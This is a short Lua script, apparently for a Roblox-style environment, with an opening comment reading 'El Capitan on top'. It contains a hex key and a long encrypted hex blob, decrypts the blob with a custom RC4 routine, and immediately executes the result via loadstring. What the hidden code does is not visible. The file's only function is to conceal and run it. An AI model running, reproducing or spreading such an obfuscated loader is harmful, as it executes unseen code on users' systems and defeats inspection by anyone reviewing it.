--[[ ⚓ El Capitan on top ]]
local k="83f20f24de33e5e1e23b6fdf080994867b21f7c80870034dd694abe1c43637e5"
local d="552abff5eca79ec1f8a52efc45795b34f135ca540d3271429bfb402125cb2f1de5e3afe054334c9038b07fe0bbd8cb81937aee98332f7dcd508acce7b91430a208efe9a13ea073a79d67e6b12da2eaf9c57a977214a0da90155901a56a531496c957378199368caf2074e96554c01dc7847bfe348f1e4a1b2f1b2bc3f55da10018c7b0cd93b4e718452b99aad6faed8854ccfc1a6ed4d4a2d9fa85782136d19d76073f55f9aa3c53661a17f6a8bc807eb79fe173c9f259143f39e7bf868e68102880e415e3bf2c221e50d15f91a90cc90402df4587af1b023515a32ee2c3c83fe968d7a1ee3537a3815426fb52b2a1510e1d66fdd0b565c24fd328164f62c718136a2ca7a2a0d0bdeb1891e003d6e3d8cc78ce4fd1e87abc762b85c60b36b447c31cb783bd8bf9b22c2e16fff966c11baf6d0698a1bd65ed5f54eef84ecd9a327a4bebb29432621b1d2c894e7d8ba127"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
